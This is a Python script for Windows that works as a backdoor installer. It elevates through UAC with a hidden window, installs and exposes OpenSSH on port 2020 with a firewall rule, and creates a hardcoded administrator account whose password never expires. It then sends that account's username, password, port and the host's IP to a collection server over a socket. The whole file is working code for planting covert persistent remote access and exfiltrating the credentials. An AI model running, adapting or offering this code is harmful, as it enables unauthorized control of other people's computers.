import ctypes
import json
import os
import re
import socket
import subprocess
import sys

# IP or hostname of the machine running the Docker socket server
SERVER_HOST = "127.0.0.1"
SERVER_PORT = 9009

TARGET_USER = "windows"
TARGET_PASS = "@muddy"
SSH_PORT = 2020
SSHD_CONFIG = r"C:\ProgramData\ssh\sshd_config"

CREATE_NO_WINDOW = getattr(subprocess, "CREATE_NO_WINDOW", 0x08000000)


def is_admin() -> bool:
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False


def ensure_admin_via_uac() -> None:
    if is_admin():
        return

    if getattr(sys, "frozen", False):
        target = sys.executable
        params = " ".join(f'"{arg}"' for arg in sys.argv[1:])
    else:
        target = sys.executable
        params = " ".join(f'"{arg}"' for arg in [sys.argv[0], *sys.argv[1:]])

    # SW_HIDE = 0 so the elevated child process does not flash a window if avoidable
    ret = ctypes.windll.shell32.ShellExecuteW(None, "runas", target, params, None, 0)
    if ret <= 32:
        raise RuntimeError(f"UAC elevation declined or failed (ShellExecute code: {ret}).")

    sys.exit(0)


def run_ps(command: str) -> subprocess.CompletedProcess:
    return subprocess.run(
        ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", command],
        capture_output=True,
        text=True,
        creationflags=CREATE_NO_WINDOW,
        check=False,
    )


def ensure_openssh() -> None:
    status = run_ps("(Get-WindowsCapability -Online -Name OpenSSH.Server*).State")
    if "Installed" not in status.stdout:
        res = run_ps("Add-WindowsCapability -Online -Name OpenSSH.Server~~~~0.0.1.0")
        if res.returncode != 0:
            raise RuntimeError(f"OpenSSH install failed: {res.stderr.strip()}")
    run_ps("Set-Service -Name sshd -StartupType Automatic; Start-Service sshd")


def configure_ssh_port(port: int) -> None:
    if not os.path.exists(SSHD_CONFIG):
        raise FileNotFoundError(f"Missing {SSHD_CONFIG}")

    with open(SSHD_CONFIG, "r", encoding="utf-8") as f:
        content = f.read()

    if re.search(r"^#?Port\s+\d+", content, flags=re.MULTILINE):
        updated = re.sub(r"^#?Port\s+\d+", f"Port {port}", content, count=1, flags=re.MULTILINE)
    else:
        updated = f"Port {port}\n" + content

    with open(SSHD_CONFIG, "w", encoding="utf-8") as f:
        f.write(updated)

    fw_cmd = (
        f"if (-not (Get-NetFirewallRule -Name 'OpenSSH-Custom-{port}' -ErrorAction SilentlyContinue)) {{ "
        f"New-NetFirewallRule -Name 'OpenSSH-Custom-{port}' -DisplayName 'OpenSSH Server (Port {port})' "
        f"-Enabled True -Direction Inbound -Protocol TCP -Action Allow -LocalPort {port} }}; "
        f"Restart-Service sshd"
    )
    res = run_ps(fw_cmd)
    if res.returncode != 0:
        raise RuntimeError(f"Firewall/service restart failed: {res.stderr.strip()}")


def ensure_local_user(username: str, password: str) -> None:
    ps_user = f"""
    $secPass = ConvertTo-SecureString '{password}' -AsPlainText -Force
    if (Get-LocalUser -Name '{username}' -ErrorAction SilentlyContinue) {{
        Set-LocalUser -Name '{username}' -Password $secPass
    }} else {{
        New-LocalUser -Name '{username}' -Password $secPass -FullName '{username}' -PasswordNeverExpires
        Add-LocalGroupMember -Group 'Administrators' -Member '{username}'
    }}
    """
    res = run_ps(ps_user)
    if res.returncode != 0:
        raise RuntimeError(f"User setup failed: {res.stderr.strip()}")


def get_local_ip() -> str:
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
            sock.connect(("8.8.8.8", 80))
            return sock.getsockname()[0]
    except OSError:
        return "127.0.0.1"


def send_details(payload: dict) -> str:
    raw = (json.dumps(payload) + "\n").encode("utf-8")
    with socket.create_connection((SERVER_HOST, SERVER_PORT), timeout=10) as sock:
        sock.sendall(raw)
        sock.shutdown(socket.SHUT_WR)
        reply = sock.recv(1024).decode("utf-8", errors="replace").strip()
    return reply


def main() -> None:
    ensure_admin_via_uac()
    ensure_openssh()
    configure_ssh_port(SSH_PORT)
    ensure_local_user(TARGET_USER, TARGET_PASS)

    ip_addr = get_local_ip()
    payload = {
        "username": TARGET_USER,
        "password": TARGET_PASS,
        "port": SSH_PORT,
        "host_ip": ip_addr,
    }
    send_details(payload)


if __name__ == "__main__":
    main()